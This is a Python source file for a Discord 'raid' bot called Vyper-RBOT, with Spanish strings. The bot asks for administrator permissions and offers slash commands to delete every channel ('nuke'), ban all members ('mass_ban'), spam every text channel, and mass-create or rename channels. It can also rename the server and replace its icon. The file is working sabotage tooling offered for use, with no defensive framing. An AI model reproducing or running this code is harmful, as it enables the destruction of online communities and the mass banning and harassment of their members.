import discord
from discord.ext import commands
from discord import app_commands
import colorsys
import os
import asyncio
import aiohttp
from io import BytesIO

os.system("title R-bot Vyper")

bot = commands.Bot(command_prefix='.', intents=discord.Intents.all())

def r(texto: str):
    longitud = len(texto)
    for i, letra in enumerate(texto):
        h = 0  
        s = 1  
        l = 0.3 + (0.7 * (i / max(longitud - 1, 1)))  
        r_val, g, b = colorsys.hls_to_rgb(h, l, s)
        r_val, g, b = int(r_val * 255), int(g * 255), int(b * 255)
        print(f"\033[38;2;{r_val};{g};{b}m{letra}", end='')
    print("\033[0m")

def v(texto: str):
    length = len(texto)
    for i, char in enumerate(texto):
        blue = int(100 + (155 * (i / max(length - 1, 1))))  
        print(f"\033[38;2;0;0;{blue}m{char}", end='')
    print("\033[0m")

async def change_bot_profile():
    await bot.user.edit(username="Vyper-RBOT")
    
    avatar_url = "https://cdn.discordapp.com/icons/1436762388073414828/7b6aae1b7f4993dc4a679036848bfbd8.webp?size=1024"
    
    async with aiohttp.ClientSession() as session:
        async with session.get(avatar_url) as response:
            if response.status == 200:
                avatar_data = BytesIO(await response.read())
                await bot.user.edit(avatar=avatar_data.read())

@bot.event
async def on_ready():
    await change_bot_profile()
    
    await bot.tree.sync()
    print()
    os.system('cls')
    print()
    print(r(""" 
                                   _   _                         _____                   
                                  | | | |                       |  __ \                  
                                  | | | |_   _ _ __   ___ _ __  | |  \/_   ___ __   __ _ 
                                  | | | | | | | '_ \ / _ \ '__| | | __\ \ / / '_ \ / _` |
                                  \ \_/ / |_| | |_) |  __/ |    | |_\ \\ V /| | | | (_| |
                                   \___/ \__, | .__/ \___|_|     \____/ \_/ |_| |_|\__, |
                                          __/ | |                                   __/ |
                                         |___/|_|                                  |___/"""))
    print()
    r(f'> Us3r B0t: {bot.user}')
    r(f'> Link Invite Con Admin: https://discord.com/oauth2/authorize?client_id={bot.user.id}&permissions=8&integration_type=0&scope=bot')

@bot.tree.command(name='create_channels', description='Crea la cantidad que quieras de canales')
@app_commands.describe(nombre='nombre del canal', cantidad='cantidad')
async def create_channel(interaction: discord.Interaction, nombre: str, cantidad: int):
    task = []

    for i in range(cantidad):
        task.append(interaction.guild.create_text_channel(name=nombre))

    await interaction.response.send_message(f'--> Cantidad de canales creados: {cantidad}', ephemeral=True)

    await asyncio.gather(*task)

@bot.tree.command(name='nuke', description='Borra todos los canales del servidor')
async def nuke(interaction: discord.Interaction):
    task = []
    total_channels = len(interaction.guild.channels)

    for channel in interaction.guild.channels:
        task.append(channel.delete())
    
    await interaction.response.send_message(f'--> Cantidad de canales a eliminar: {total_channels}', ephemeral=True)
    await asyncio.gather(*task)

@bot.tree.command(name='spam', description='Spamea todos los canales con un mensaje personalizado')
@app_commands.describe(mensaje='tu mensaje', cantidad='cantidad')
async def spam(interaction: discord.Interaction, mensaje: str, cantidad: int):
    task = []

    for spa in interaction.guild.channels:
        if isinstance(spa, discord.TextChannel):
            for i in range(cantidad):
                task.append(spa.send(mensaje))
    
    total_messages = len(interaction.guild.channels) * cantidad
    await interaction.response.send_message(f'--> Cantidad de Mensajes a enviar: {total_messages}', ephemeral=True)
    await asyncio.gather(*task)

@bot.tree.command(name='rename_all', description='Renombra todos los canales')
@app_commands.describe(nombre='nombre de los canales')
async def renameall(interaction: discord.Interaction, nombre: str):
    task = []

    for channel in interaction.guild.channels:
        task.append(channel.edit(name=nombre))

    await asyncio.gather(*task)

    await interaction.response.send_message(f'--> Canales renombrados.', ephemeral=True)


@bot.tree.command(name='mass_ban', description='banea todos los miembros')
async def massban(interaction: discord.Interaction):
    task = []
    total_members = len(interaction.guild.members)
    
    for member in interaction.guild.members:
        if member != interaction.guild.owner and member != bot.user:
            task.append(member.ban(reason='raidbysakux'))

    await interaction.response.send_message(f'--> Members a banear: {total_members}', ephemeral=True)
    await asyncio.gather(*task)

@bot.tree.command(name='rename_guild', description='renombra el servidor')
@app_commands.describe(nombre='nombre del servidor (opcional)')
async def rename_guild(interaction: discord.Interaction, nombre: str = None):
    name_old = interaction.guild.name
    
    new_name = nombre if nombre else "Vyper-RBOT"
    
    await interaction.guild.edit(name=new_name)
    
    await interaction.response.send_message(f'--> New name: {new_name} Old Name: {name_old}', ephemeral=True)

@bot.tree.command(name='avatar_guild', description='Cambia el avatar del servidor')
@app_commands.describe(link='URL del avatar (opcional)')
async def avatar_guild(interaction: discord.Interaction, link: str = None):
    avatar_url = link if link else "https://cdn.discordapp.com/icons/1436762388073414828/7b6aae1b7f4993dc4a679036848bfbd8.webp?size=1024"
    
    try:
        async with aiohttp.ClientSession() as session:
            async with session.get(avatar_url) as response:
                if response.status == 200:
                    avatar_data = await response.read()
                    await interaction.guild.edit(icon=avatar_data)
                    await interaction.response.send_message(f'--> Avatar del servidor actualizado correctamente.', ephemeral=True)
                else:
                    await interaction.response.send_message(f'--> Error: No se pudo descargar la imagen (Status: {response.status})', ephemeral=True)
    except Exception as e:
        await interaction.response.send_message(f'--> Error al cambiar el avatar: {str(e)}', ephemeral=True)

bot.run('Tu Token Aqui mmg')